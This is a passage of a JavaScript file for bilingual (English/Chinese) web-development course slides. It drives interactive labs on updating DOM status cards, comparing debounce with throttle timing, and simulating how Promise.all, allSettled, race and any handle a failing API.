      var domVal = document.getElementById('dom-val-rate');
      var liveCard = document.getElementById('dom-live-card');
      var livePill = document.getElementById('dom-live-pill');
      var liveFill = document.getElementById('dom-live-fill');
      var liveCap = document.getElementById('dom-live-caption');
      var domConsole = document.getElementById('dom-lab-console');

      function renderDomLab() {
        domBtns.forEach(function(b) { b.classList.toggle('is-active', b.dataset.domStatus === domStatus); });
        if (domVal) domVal.textContent = domRate + '%';
        if (liveCard) {
          liveCard.dataset.status = domStatus;
          liveCard.style.borderColor = domStatus === 'done' ? '#0d9488' : (domStatus === 'active' ? '#0284c7' : '#94a3b8');
          liveCard.style.background = domStatus === 'done' ? '#f0fdfa' : (domStatus === 'active' ? '#eff6ff' : '#ffffff');
        }
        if (livePill) {
          livePill.className = 'web-lab-badge' + (domStatus === 'active' ? ' is-warn' : '');
          livePill.textContent = domStatus === 'done'
            ? (isEn ? 'done ✅ Completed' : 'done ✅ 已完成')
            : (domStatus === 'active' ? (isEn ? 'active ⚡ In Progress' : 'active ⚡ 進行中') : (isEn ? 'todo 📝 Pending' : 'todo 📝 待辦中'));
        }
        if (liveFill) liveFill.style.width = domRate + '%';
        if (liveCap) liveCap.textContent = (isEn ? "Width driven by style.setProperty('--progress', '" : "目前寬度由 style.setProperty('--progress', '") + domRate + "%')";
        if (domConsole) {
          domConsole.textContent =
            "card.dataset.status = '" + domStatus + "';\n" +
            "card.classList.toggle('is-done', " + (domStatus === 'done') + ");\n" +
            "fill.style.setProperty('--progress', '" + domRate + "%');";
        }
      }
      domBtns.forEach(function(btn) {
        btn.addEventListener('click', function(e) { e.stopPropagation(); domStatus = btn.dataset.domStatus; renderDomLab(); });
      });
      if (domSlider) {
        ['click', 'mousedown', 'keydown'].forEach(function(ev) { domSlider.addEventListener(ev, function(e) { e.stopPropagation(); }); });
        domSlider.addEventListener('input', function() { domRate = Number(domSlider.value); renderDomLab(); });
      }
      renderDomLab();
    }

    /* --- Lab F: Debounce vs Throttle Timing Simulator --- */
    var dbStage = document.getElementById('ch04-debounce-lab');
    if (dbStage && !dbStage.dataset.labInit) {
      dbStage.dataset.labInit = 'true';
      var rawN = 0, thrN = 0, debN = 0, lastThr = 0, debTimer = null, burstTimer = null;
      var fireBtn = document.getElementById('db-fire-btn');
      var burstBtn = document.getElementById('db-burst-btn');
      var resetBtn = document.getElementById('db-reset-btn');
      var cntRaw = document.getElementById('db-cnt-raw');
      var cntThr = document.getElementById('db-cnt-thr');
      var cntDeb = document.getElementById('db-cnt-deb');
      var laneRaw = document.getElementById('db-lane-raw');
      var laneThr = document.getElementById('db-lane-thr');
      var laneDeb = document.getElementById('db-lane-deb');

      function pushDot(lane, label, cls) {
        if (!lane) return;
        if (lane.children.length >= 10) lane.removeChild(lane.firstChild);
        var sp = document.createElement('span');
        sp.className = 'el-chip' + (cls ? ' ' + cls : '');
        sp.textContent = label;
        lane.appendChild(sp);
      }
      function updateDbLabels() {
        var unit = isEn ? ' calls' : ' 次';
        if (cntRaw) cntRaw.textContent = rawN + unit;
        if (cntThr) cntThr.textContent = thrN + unit;
        if (cntDeb) cntDeb.textContent = debN + unit;
      }
      function fireOnce() {
        var now = Date.now();
        rawN++;
        pushDot(laneRaw, '#' + rawN, 'is-macro');
        if (now - lastThr >= 400) {
          lastThr = now;
          thrN++;
          pushDot(laneThr, 'T#' + thrN, 'is-micro');
        }
        if (debTimer) clearTimeout(debTimer);
        debTimer = setTimeout(function() {
          debN++;
          pushDot(laneDeb, 'D#' + debN, '');
          updateDbLabels();
        }, 500);
        updateDbLabels();
      }
      if (fireBtn) fireBtn.addEventListener('click', function(e) { e.stopPropagation(); fireOnce(); });
      if (burstBtn) {
        burstBtn.addEventListener('click', function(e) {
          e.stopPropagation();
          if (burstTimer) clearInterval(burstTimer);
          var left = 8;
          fireOnce();
          left--;
          burstTimer = setInterval(function() {
            if (left <= 0) { clearInterval(burstTimer); burstTimer = null; return; }
            fireOnce();
            left--;
          }, 90);
        });
      }
      if (resetBtn) {
        resetBtn.addEventListener('click', function(e) {
          e.stopPropagation();
          if (burstTimer) { clearInterval(burstTimer); burstTimer = null; }
          if (debTimer) { clearTimeout(debTimer); debTimer = null; }
          rawN = 0; thrN = 0; debN = 0; lastThr = 0;
          [laneRaw, laneThr, laneDeb].forEach(function(ln) { if (ln) ln.replaceChildren(); });
          updateDbLabels();
        });
      }
      updateDbLabels();
    }

    /* --- Lab G: Promise Combinators Simulator --- */
    var asyncStage = document.getElementById('ch04-async-lab');
    if (asyncStage && !asyncStage.dataset.labInit) {
      asyncStage.dataset.labInit = 'true';
      var asyncMode = 'all';
      var injectFail = false;
      var aBtns = asyncStage.querySelectorAll('[data-async-mode]');
      var failBtn = document.getElementById('async-fail-toggle');
      var stBadge = document.getElementById('async-status-badge');
      var tmBadge = document.getElementById('async-time-badge');
      var aConsole = document.getElementById('async-lab-console');
      var aExplain = document.getElementById('async-lab-explain');

      function renderAsyncLab() {
        aBtns.forEach(function(b) { b.classList.toggle('is-active', b.dataset.asyncMode === asyncMode); });
        if (failBtn) {
          failBtn.classList.toggle('is-active', injectFail);
          failBtn.textContent = injectFail
            ? (isEn ? '💥 API #2 Injecting 500 Error' : '💥 API #2 模擬：500 錯誤')
            : (isEn ? '✅ API #2 Healthy (200 OK)' : '✅ API #2 模擬：正常 200 OK');
        }
        var ok = true, time = 400, out = '', exp = '';
        if (asyncMode === 'all') {
          if (!injectFail) {
            out = "Promise.all([api1(300ms), api2(400ms), api3(250ms)])\n➔ Fulfilled: [tasks, stats, tips]";
            exp = isEn ? 'All 3 succeeded! Resolves at max(300,400,250) = 400ms.' : '三支 API 全數成功！僅等最慢的一支，總耗時 400ms。';
          } else {
            ok = false; time = 400;
            out = "Promise.all([api1(300ms), api2_FAIL(400ms), api3(250ms)])\n➔ ❌ REJECTED immediately at 400ms (Fail-Fast): Error('500')";
            exp = isEn ? 'Fail-Fast! One rejection rejects the entire Promise.all() result.' : 'Fail-Fast 機制！API #2 一失敗整包立刻 Reject，連同成功的結果也拿不到。';
          }
        } else if (asyncMode === 'allSettled') {
          time = 400;
          if (!injectFail) {
            out = "Promise.allSettled([...]) ➔ All 3 { status: 'fulfilled', value }";
            exp = isEn ? 'Never rejects; waits for all 3 and reports each status cleanly.' : '等待全部落定，三張儀表板卡片皆回報 fulfilled。';
          } else {
            out = "[\n  { status: 'fulfilled', value: tasks },\n  { status: 'rejected',  reason: '500' },\n  { status: 'fulfilled', value: tips }\n]";
            exp = isEn ? 'Fault-tolerant! API #2 failed, yet UI still renders tasks & tips.' : '容錯首選！即使 API #2 失敗，仍保留其餘 2 筆成功資料局部渲染。';
          }
        } else if (asyncMode === 'race') {
          time = 250;
          out = "Promise.race([api1(300ms), api2(400ms), api3(250ms)])\n➔ Settled at 250ms with API #3 result (tips)!";
          exp = isEn ? 'First settled wins (250ms); note if the fastest one rejects, race rejects.' : '最快落定者勝出 (250ms)：常用於搭配 AbortSignal.timeout 實作超時競速。';
        } else {
          time = 250;
          out = "Promise.any([api1(300ms), api2(400ms), api3(250ms)])\n➔ Fulfilled at 250ms with first SUCCESS (API #3)!";
          exp = isEn ? 'First fulfilled wins and ignores individual rejections unless ALL fail.' : '忽略單一失敗，只取最快成功回傳者（多節點備援首選）。';
        }
        if (stBadge) {
          stBadge.className = 'web-lab-badge' + (ok ? '' : ' is-danger');
          stBadge.textContent = ok ? (isEn ? '✅ Fulfilled / Settled' : '✅ 成功 / 落定回傳') : (isEn ? '❌ Rejected (Fail-Fast)' : '❌ 整批失敗 Rejected');
        }
        if (tmBadge) tmBadge.textContent = (isEn ? 'Total Time: ' : '總耗時：') + time + 'ms';
        if (aConsole) aConsole.textContent = out;
        if (aExplain) aExplain.textContent = exp;
      }
      aBtns.forEach(function(btn) {
        btn.addEventListener('click', function(e) { e.stopPropagation(); asyncMode = btn.dataset.asyncMode; renderAsyncLab(); });
      });
      if (failBtn) {
        failBtn.addEventListener('click', function(e) { e.stopPropagation(); injectFail = !injectFail; renderAsyncLab(); });
      }
      renderAsyncLab();
    }
  }
  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', initWebSlides);
  } else {
    initWebSlides();
  }
  setTimeout(initWebSlides, 400);
})();
</script>
